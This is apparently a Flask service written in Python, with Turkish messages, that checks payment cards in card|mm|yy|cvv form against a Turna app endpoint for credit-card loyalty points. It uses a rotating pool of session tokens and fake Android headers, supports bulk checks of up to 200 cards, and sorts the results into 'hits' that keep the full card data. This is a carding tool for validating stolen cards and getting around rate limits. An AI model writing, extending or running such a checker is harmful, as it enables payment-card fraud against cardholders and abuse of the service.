import os
import random
import threading
import time
from datetime import datetime
from functools import wraps

from flask import Flask, request, jsonify
import requests

app = Flask(__name__)

API_KEY = os.environ.get("API_KEY", "").strip()
TURNA_URL = "https://apix.turna.com/v1/accounts/user/creditCardPoints?lang=tr"

lock = threading.Lock()

def load_tokens():
    raw = os.environ.get("TURNA_TOKENS", "")
    tokens = [line.strip() for line in raw.splitlines() if "|" in line]
    print(f"[*] {len(tokens)} token yüklendi")
    return tokens

TOKENS = load_tokens()
user_card_count = {}

def get_token(user_id=0):
    if not TOKENS:
        return None
    with lock:
        if user_id not in user_card_count:
            user_card_count[user_id] = {
                "count": 0,
                "index": random.randint(0, len(TOKENS) - 1),
            }
        if user_card_count[user_id]["count"] >= 5:
            user_card_count[user_id]["index"] = (
                user_card_count[user_id]["index"] + 1
            ) % len(TOKENS)
            user_card_count[user_id]["count"] = 0
        user_card_count[user_id]["count"] += 1
        return TOKENS[user_card_count[user_id]["index"]]

def remove_token(token_line):
    with lock:
        if token_line in TOKENS:
            TOKENS.remove(token_line)
            print(f"[!] Token silindi, kalan: {len(TOKENS)}")

def normalize_year(year):
    year = year.strip()
    if len(year) == 2:
        return f"20{year}"
    return year

def check_card(card_data, user_id=0):
    if not TOKENS:
        return {"status": "error", "message": "Token listesi boş"}

    try:
        parts = card_data.split("|")
        if len(parts) != 4:
            return {"status": "error", "message": "Format: card|mm|yy|cvv"}

        card_number = parts[0].strip()
        exp_month = parts[1].strip().zfill(2)
        exp_year = normalize_year(parts[2])
        cvv = parts[3].strip()

        token_line = get_token(user_id)
        if not token_line:
            return {"status": "error", "message": "Token yok"}

        token_data = token_line.split("|")
        session_id = token_data[0]
        session_token = token_data[1]

        payload = {
            "appVersion": "10.55",
            "cardHolder": "AHMET KAYA",
            "cardType": "visa",
            "cardNumber": card_number,
            "expirationMonth": exp_month,
            "expirationYear": exp_year,
            "ccv": cvv,
            "membershipType": 0,
        }

        headers = {
            "User-Agent": "okhttp/4.9.2",
            "turna-session-id": session_id,
            "turna-session-token": session_token,
            "turna-user-agent": "10.55 - android",
            "accept-language": "tr",
            "Content-Type": "application/json; charset=UTF-8",
        }

        response = requests.post(
            TURNA_URL, json=payload, headers=headers, timeout=15
        )

        body_lower = response.text.lower()

        if "daily limit" in body_lower or "limit" in body_lower:
            remove_token(token_line)
            return {"status": "error", "message": "limit doldu, token silindi"}

        if response.status_code == 401:
            remove_token(token_line)
            return {"status": "error", "message": "token expired, silindi"}

        try:
            result = response.json()
        except Exception:
            return {
                "status": "error",
                "message": f"JSON yok: {response.text[:120]}",
            }

        if "Point" in result:
            points = result.get("Point", 0)
            program = result.get("Program", "Unknown")
            masked = f"{card_number[:4]}****{card_number[-4:]}"

            if points and points > 0:
                return {
                    "status": "hit",
                    "card": masked,
                    "full": card_data,
                    "points": points,
                    "program": program,
                }
            return {
                "status": "free",
                "card": masked,
                "full": card_data,
                "points": 0,
                "program": program,
            }

        return {
            "status": "error",
            "message": f"Response: {response.text[:120]}",
        }

    except requests.exceptions.Timeout:
        return {"status": "error", "message": "turna timeout"}
    except Exception as e:
        return {"status": "error", "message": f"Hata: {str(e)}"}

def extract_card_from_query(qs: str):
    if not qs:
        return None
    if "cc=" in qs:
        return qs.split("cc=", 1)[1].strip().strip("/").strip()
    if "|" in qs:
        return qs.strip()
    return None

def require_auth(f):
    @wraps(f)
    def wrapper(*args, **kwargs):
        if API_KEY:
            key = request.headers.get("X-API-Key", "").strip()
            if key != API_KEY:
                return jsonify({"error": "unauthorized"}), 401
        return f(*args, **kwargs)
    return wrapper

@app.route("/", methods=["GET"])
def root():
    qs = request.query_string.decode("utf-8", errors="ignore")
    card = extract_card_from_query(qs)

    if not card:
        return jsonify({
            "status": "ok",
            "service": "turna-points-api",
            "tokens": len(TOKENS),
            "usage": "/?maxipuan?cc=4532|12|28|123",
            "time": datetime.utcnow().isoformat() + "Z",
        })

    uid = request.args.get("uid", 0)
    result = check_card(card, user_id=uid)
    return jsonify(result)

@app.route("/check", methods=["POST"])
@require_auth
def check_single():
    data = request.get_json(silent=True) or {}
    card = data.get("card", "").strip()
    if not card:
        return jsonify({"error": "card gerekli"}), 400
    return jsonify(check_card(card, user_id=data.get("uid", 0)))

@app.route("/check/bulk", methods=["POST"])
@require_auth
def check_bulk():
    data = request.get_json(silent=True) or {}
    cards = data.get("cards", [])
    uid = data.get("uid", 0)

    if not isinstance(cards, list) or not cards:
        return jsonify({"error": "cards liste olmalı"}), 400
    if len(cards) > 200:
        return jsonify({"error": "max 200"}), 400

    hits, frees, errors = [], [], []
    for card in cards:
        card = card.strip()
        if "|" not in card:
            errors.append({"card": card, "message": "format"})
            continue
        r = check_card(card, user_id=uid)
        if r["status"] == "hit":
            hits.append(r)
        elif r["status"] == "free":
            frees.append(r)
        else:
            errors.append({"card": card, "message": r.get("message", "")})
        time.sleep(0.25)

    return jsonify({
        "total": len(cards),
        "hits": hits,
        "frees": frees,
        "errors": errors,
        "summary": {"hit": len(hits), "free": len(frees), "error": len(errors)},
    })

@app.route("/admin/add-tokens", methods=["POST"])
@require_auth
def add_tokens():
    data = request.get_json(silent=True) or {}
    added = 0
    with lock:
        for t in data.get("tokens", []):
            t = t.strip()
            if "|" in t and len(t.split("|")) >= 2 and t not in TOKENS:
                TOKENS.append(t)
                added += 1
    return jsonify({"added": added, "total": len(TOKENS)})
